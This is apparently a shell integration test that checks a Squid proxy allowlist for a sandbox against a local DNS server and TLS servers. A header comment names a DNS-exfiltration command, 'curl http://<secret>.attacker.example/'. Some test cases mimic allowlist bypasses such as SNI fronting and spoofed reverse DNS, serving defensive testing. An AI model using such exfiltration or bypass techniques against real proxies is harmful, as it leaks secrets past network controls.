#!/bin/sh
# Integration test of the proxy allowlist with a real Squid: runs
# proxy/squid.conf and proxy/reload-allowlist.sh against a local DNS server
# and checks what gets through.
#
# Needs root (ports 53, 80 and 443 on loopback addresses), a squid built with
# OpenSSL (Debian/Ubuntu: package squid-openssl), dnsmasq, curl, openssl and
# python3:  sudo scripts/test-proxy.sh
#
# What it checks:
#   - an allowlisted name is allowed, another name is denied
#   - a URL with an IP address is denied even if the REVERSE DNS of that
#     address names an allowlisted host. Without "dstdomain -n" Squid looks up
#     the PTR record and compares it with the allowlist, so anyone who
#     controls the reverse DNS of an address could name it "pypi.org".
#   - the same for a host:port entry and for a project allowlist
#   - a denied name is never resolved: no DNS query for it reaches the DNS
#     server (else "curl http://<secret>.attacker.example/" leaks the secret
#     to the attacker's DNS server although the request gets a 403), while
#     IP, IP:port and project IP entries keep working
#   - a refused CONNECT is answered with a 403, not with a certificate
#   - the name in the TLS handshake (SNI) of a CONNECT has to be allowed too:
#     the web server here answers for every name, like a CDN that hosts an
#     allowlisted host and others behind one address. Another name is cut off
#     before it reaches the server, and it is never resolved. So is a tunnel
#     that does not start with a TLS handshake.
#   - a request from the address that proxy, fetcher or LLM gateway have in
#     a session network gets nothing, not even what every session may reach:
#     the proxy serves the sandbox, not the containers next to it
#   - the check `ocbox doctor` makes: a CONNECT to an allowlisted name that
#     does not exist, with another name in the handshake, is cut off before
#     the proxy looks for the host, and the proxy log says "terminate" and
#     the name (doctor reads that line)
set -eu
repo=$(cd "$(dirname "$0")/.." && pwd)
for tool in squid dnsmasq curl openssl python3; do
  command -v "$tool" >/dev/null || { echo "missing: $tool" >&2; exit 2; }
done
[ "$(id -u)" = 0 ] || { echo "run as root (sudo $0)" >&2; exit 2; }
squid -v | grep -q -e '--with-openssl' || { echo "this squid is built without OpenSSL (Debian/Ubuntu: apt install squid-openssl)" >&2; exit 2; }

dns=127.0.0.2      # test DNS server
web=127.0.0.3      # "allowed.test"; its PTR says allowed.test too
ptr=127.0.0.4      # PTR allowed.test, PTR-only: no name on any list points here
ptrhp=127.0.0.5    # PTR hostport.test (host:port entry)
ptrproj=127.0.0.6  # PTR project.test (project allowlist)
ipent=127.0.0.7    # IP entry of the global allowlist
iphp=127.0.0.8     # IP:port entry (port 80)
ipproj=127.0.0.9   # IP entry of the project allowlist
infra=127.0.0.20   # address of the fetcher in the session network
port=3199          # the proxy under test

tmp=$(mktemp -d)
chmod 755 "$tmp"
pids=""
cleanup() {
  for p in $pids; do kill "$p" 2>/dev/null || true; done
  rm -r -f -- "$tmp"
}
trap cleanup EXIT

mkdir "$tmp/www" "$tmp/allow" "$tmp/projects" "$tmp/sessions" "$tmp/out"
echo ok > "$tmp/www/index.html"
printf 'allowed.test\nhostport.test:80\ntlsport.test:8443\nallowed-1.ocbox-doctor.invalid\n%s\n%s:80\n' $ipent $iphp > "$tmp/allow/test.txt"
printf 'project.test\n%s\n' $ipproj > "$tmp/projects/proj-1.txt"
echo "127.0.0.0/8 proj-1 $infra,not-an-address" > "$tmp/sessions/s1.txt"
# a session without a project list: its addresses count as well
echo "127.0.0.0/8 no-list 127.0.0.21" > "$tmp/sessions/s2.txt"

dnsmasq --keep-in-foreground --no-resolv --no-hosts --listen-address=$dns --bind-interfaces \
  --log-queries --log-facility="$tmp/dns.log" \
  --address=/allowed.test/$web --address=/hostport.test/$web --address=/project.test/$web \
  --address=/tlsport.test/$web \
  --ptr-record=3.0.0.127.in-addr.arpa,allowed.test \
  --ptr-record=4.0.0.127.in-addr.arpa,allowed.test \
  --ptr-record=5.0.0.127.in-addr.arpa,hostport.test \
  --ptr-record=6.0.0.127.in-addr.arpa,project.test >"$tmp/dnsmasq.log" 2>&1 &
pids="$pids $!"
for ip in $web $ptr $ptrhp $ptrproj $ipent $iphp $ipproj; do
  (cd "$tmp/www" && exec python3 -m http.server 80 --bind "$ip") >/dev/null 2>&1 &
  pids="$pids $!"
done

# TLS server that answers for every name and writes down the names it was
# asked for (one certificate for all: the checks below run curl with -k)
cat > "$tmp/tls.py" <<'EOF'
import http.server, ssl, sys

class Handler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200)
        self.send_header("Content-Length", "3")
        self.end_headers()
        self.wfile.write(b"ok\n")

    def log_message(self, *args):
        pass

def seen(sock, name, ctx):
    with open(sys.argv[4], "a") as f:
        f.write("sni=%s\n" % name)

ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
ctx.load_cert_chain(sys.argv[3])
ctx.sni_callback = seen
srv = http.server.ThreadingHTTPServer((sys.argv[1], int(sys.argv[2])), Handler)
srv.socket = ctx.wrap_socket(srv.socket, server_side=True)
srv.serve_forever()
EOF
# the certificate of the web servers, and the one of the proxy's ssl-bump
# port as proxy/entrypoint.sh creates it
for f in "$tmp/web.pem" "$tmp/out/tls.pem"; do
  openssl req -x509 -newkey rsa:2048 -nodes -days 2 -subj "/CN=test" -keyout "$f" -out "$f" 2>/dev/null
done
: > "$tmp/sni.log"
for addr in "$web 443" "$web 8443" "$ipent 443"; do
  # shellcheck disable=SC2086
  python3 "$tmp/tls.py" $addr "$tmp/web.pem" "$tmp/sni.log" >/dev/null 2>&1 &
  pids="$pids $!"
done

ALLOWLIST_DIRS="$tmp/allow" PROJECT_DIR="$tmp/projects" SESSION_DIR="$tmp/sessions" ALLOWLIST_OUT="$tmp/out" \
  sh "$repo/proxy/reload-allowlist.sh" >/dev/null
cp "$repo/proxy/tls-name.sh" "$tmp/tls-name"
sed -e "s#/run/squid#$tmp/out#g" -e "s#/usr/local/bin/tls-name#$tmp/tls-name#" -e "s#^http_port 3128 #http_port 127.0.0.1:$port #" \
    -e "s#stdio:/dev/stdout#stdio:$tmp/squid.log#" "$repo/proxy/squid.conf" > "$tmp/squid.conf"
echo "dns_nameservers $dns" >> "$tmp/squid.conf"
chmod -R a+rwX "$tmp"
squid -N -f "$tmp/squid.conf" >"$tmp/squid.out" 2>&1 &
pids="$pids $!"

i=0
until curl -s -o /dev/null -m 2 --noproxy '' -x "http://127.0.0.1:$port" "http://denied.test/"; do
  i=$((i + 1))
  [ "$i" -lt 30 ] || { echo "squid did not start:" >&2; cat "$tmp/squid.out" >&2; exit 1; }
  sleep 1
done

fail=0
check() { # check <want http code> <url> <what>
  got=$(curl -s -o /dev/null -m 15 --noproxy '' -x "http://127.0.0.1:$port" -w '%{http_code}' "$2" || true)
  if [ "$got" = "$1" ]; then
    echo "ok    $got  $3"
  else
    echo "FAIL  $got (want $1)  $3  [$2]"
    fail=1
  fi
}
check 200 "http://allowed.test/"   "allowlisted name"
check 200 "http://hostport.test/"  "allowlisted host:port"
check 200 "http://project.test/"   "host of the project allowlist"
check 403 "http://denied.test/"    "name that is not on the list"
check 403 "http://$web/"           "IP address of an allowlisted host (the list holds names)"
check 403 "http://$ptr/"           "IP address whose reverse DNS names an allowlisted host"
check 403 "http://$ptrhp/"         "IP address whose reverse DNS names a host:port entry"
check 403 "http://$ptrproj/"       "IP address whose reverse DNS names a project host"
check 200 "http://$ipent/"         "IP entry"
check 200 "http://$iphp/"          "IP:port entry"
check 200 "http://$ipproj/"        "IP entry of the project allowlist"
check 403 "http://leak-http.denied.test/"      "denied name (HTTP)"
check 403 "http://leak-port.denied.test:80/"   "denied name on the port of an IP:port entry"

# From the address of the fetcher in a session network: nothing, whatever
# the lists of that session and the global one allow.
from() { # from <address> <want http code> <url> <what>
  got=$(curl -s -o /dev/null -m 15 --interface "$1" --noproxy '' -x "http://127.0.0.1:$port" -w '%{http_code}' "$3" || true)
  if [ "$got" = "$2" ]; then
    echo "ok    $got  $4"
  else
    echo "FAIL  $got (want $2)  $4  [$3 from $1]"
    fail=1
  fi
}
from $infra 403 "http://allowed.test/"  "allowlisted name, asked from the fetcher's address in a session network"
from $infra 403 "http://project.test/"  "project host, asked from the fetcher's address"
from $infra 403 "http://$ipent/"        "IP entry, asked from the fetcher's address"
from 127.0.0.21 403 "http://allowed.test/" "allowlisted name, from such an address of a session without a project list"
from 127.0.0.22 200 "http://allowed.test/" "allowlisted name, from another address of the session (the sandbox)"
got=$(curl -sk -o /dev/null -m 15 --interface $infra --noproxy '' -x "http://127.0.0.1:$port" -w '%{http_code}' "https://allowed.test/" || true)
if [ "$got" = 200 ]; then
  echo "FAIL  an allowlisted name over TLS came through from the fetcher's address"
  fail=1
else
  echo "ok    $got  allowlisted name over TLS, asked from the fetcher's address"
fi

# CONNECT: the proxy's answer is in http_connect. A refused one is a 403, the
# proxy must not answer 200 and serve an error with its own certificate.
connect() { # connect <want http_connect code> <url> <what>
  got=$(curl -sk -o /dev/null -m 15 --noproxy '' -x "http://127.0.0.1:$port" -w '%{http_connect}' "$2" || true)
  if [ "$got" = "$1" ]; then
    echo "ok    $got  $3"
  else
    echo "FAIL  $got (want $1)  $3  [$2]"
    fail=1
  fi
}
connect 403 "https://leak-connect.denied.test/" "denied name (CONNECT)"
connect 403 "https://allowed.test:8443/"        "allowlisted name on another port (CONNECT)"
connect 403 "https://tlsport.test/"             "host:port entry on port 443 (CONNECT)"
connect 403 "https://$web/"                     "IP address of an allowlisted host (CONNECT)"

# TLS through the proxy. "--connect-to" makes curl ask the proxy for one host
# (CONNECT) and the server in the tunnel for another (SNI).
tls() { # tls <pass|cut> <what> <curl arguments>
  want=$1 what=$2
  shift 2
  got=$(curl -sk -o /dev/null -m 15 --noproxy '' -x "http://127.0.0.1:$port" -w '%{http_code}' "$@" || true)
  if { [ "$want" = pass ] && [ "$got" = 200 ]; } || { [ "$want" = cut ] && [ "$got" = 000 ]; }; then
    echo "ok    $got  $what"
  else
    echo "FAIL  $got (want $want)  $what  [$*]"
    fail=1
  fi
}
tls pass "TLS to an allowlisted name"                   "https://allowed.test/"
tls pass "TLS to a host of the project allowlist"       "https://project.test/"
tls pass "TLS to a host:port entry"                     "https://tlsport.test:8443/"
tls pass "TLS to an IP entry"                           "https://$ipent/"
tls pass "TLS to an IP entry, any name (the entry names the address)" \
  "https://sni-ip.other.test/" --connect-to "sni-ip.other.test:443:$ipent:443"
tls pass "TLS name of another allowlisted host" \
  "https://project.test/" --connect-to "project.test:443:allowed.test:443"
tls cut  "TLS name that is not on the list (CONNECT to an allowlisted host)" \
  "https://sni-front.denied.test/" --connect-to "sni-front.denied.test:443:allowed.test:443"
tls cut  "TLS name that is not on the list (CONNECT to a host:port entry)" \
  "https://sni-port.denied.test:8443/" --connect-to "sni-port.denied.test:8443:tlsport.test:8443"
tls cut  "TLS name that is only allowed on 80/443, on the port of a host:port entry" \
  "https://allowed.test:8443/" --connect-to "allowed.test:8443:tlsport.test:8443"
tls cut  "TLS name of a host:port entry on port 443" \
  "https://tlsport.test/" --connect-to "tlsport.test:443:allowed.test:443"
# what `ocbox doctor` does (doctorScript, tlsNameVerdict in internal/oc): the
# allowlisted host does not exist, the proxy answers the CONNECT and cuts the
# handshake off without looking for it
got=$(curl -sk -o /dev/null -m 15 --noproxy '' -x "http://127.0.0.1:$port" -w '%{http_connect}/%{http_code}' \
  --connect-to "other-1.ocbox-doctor.invalid:443:allowed-1.ocbox-doctor.invalid:443" "https://other-1.ocbox-doctor.invalid/" || true)
if [ "$got" = 200/000 ] && grep -q ' CONNECT allowed-1\.ocbox-doctor\.invalid:443 [^ ]* terminate other-1\.ocbox-doctor\.invalid$' "$tmp/squid.log"; then
  echo "ok    cut  the check of ocbox doctor: other TLS name, and the log line doctor reads"
else
  echo "FAIL  '$got'  the check of ocbox doctor: other TLS name, and the log line doctor reads"
  grep 'ocbox-doctor' "$tmp/squid.log" || true
  fail=1
fi
# -p: curl tunnels plain HTTP through a CONNECT
tls cut  "tunnel that does not start with a TLS handshake"  -p "http://allowed.test/"
# a handshake without a name: cut off for a name entry (the server could pick
# the site by the Host header of the encrypted request), fine for an IP entry
noname() { # noname <CONNECT target> : first line of the answer in the tunnel
  python3 - "$port" "$1" <<'EOF' 2>/dev/null || true
import socket, ssl, sys
s = socket.create_connection(("127.0.0.1", int(sys.argv[1])), timeout=15)
s.sendall(("CONNECT %s HTTP/1.1\r\nHost: %s\r\n\r\n" % (sys.argv[2], sys.argv[2])).encode())
if b" 200 " in s.recv(4096):
    t = ssl._create_unverified_context().wrap_socket(s)  # no server_hostname: no SNI
    t.sendall(b"GET / HTTP/1.0\r\n\r\n")
    print(t.recv(4096).split(b"\r\n")[0].decode())
EOF
}
got=$(noname "$ipent:443")
case "$got" in
  *" 200 "*) echo "ok    200  TLS without a name to an IP entry" ;;
  *) echo "FAIL  '$got'  TLS without a name to an IP entry"; fail=1 ;;
esac
cp "$tmp/sni.log" "$tmp/sni.log.before"
for target in allowed.test:443 project.test:443 tlsport.test:8443; do
  got=$(noname "$target")
  if [ -z "$got" ]; then echo "ok    cut  TLS without a name to $target"; else echo "FAIL  '$got'  TLS without a name to $target"; fail=1; fi
done
cmp -s "$tmp/sni.log" "$tmp/sni.log.before" || { echo "FAIL  a handshake without a name reached the web server"; fail=1; }

# the web server was never asked for a refused name, but for the others (so
# the log works and the handshakes above really carried their names)
if grep 'denied\.test' "$tmp/sni.log"; then
  echo "FAIL  a refused TLS name reached the web server, see above"
  fail=1
else
  echo "ok    no refused TLS name reached the web server"
fi
for name in allowed.test project.test tlsport.test sni-ip.other.test None; do
  grep -qx "sni=$name" "$tmp/sni.log" || { echo "FAIL  the web server did not see the TLS name $name"; fail=1; }
done

# no DNS query for any denied name (the start loop above asked for one too)
sleep 1
if grep -i -e 'query\[.*denied\.test' -e 'query\[.*ocbox-doctor' "$tmp/dns.log"; then
  echo "FAIL  the proxy resolved denied names (DNS exfiltration), see above"
  fail=1
else
  echo "ok    no DNS query for denied names"
fi
grep -q 'query\[.*allowed\.test' "$tmp/dns.log" || { echo "FAIL  no DNS query in the log at all (dnsmasq logging broken?)"; fail=1; }
[ "$fail" = 0 ] || { echo "--- squid log:"; cat "$tmp/squid.log" 2>/dev/null; exit 1; }
echo "proxy allowlist: all checks passed"
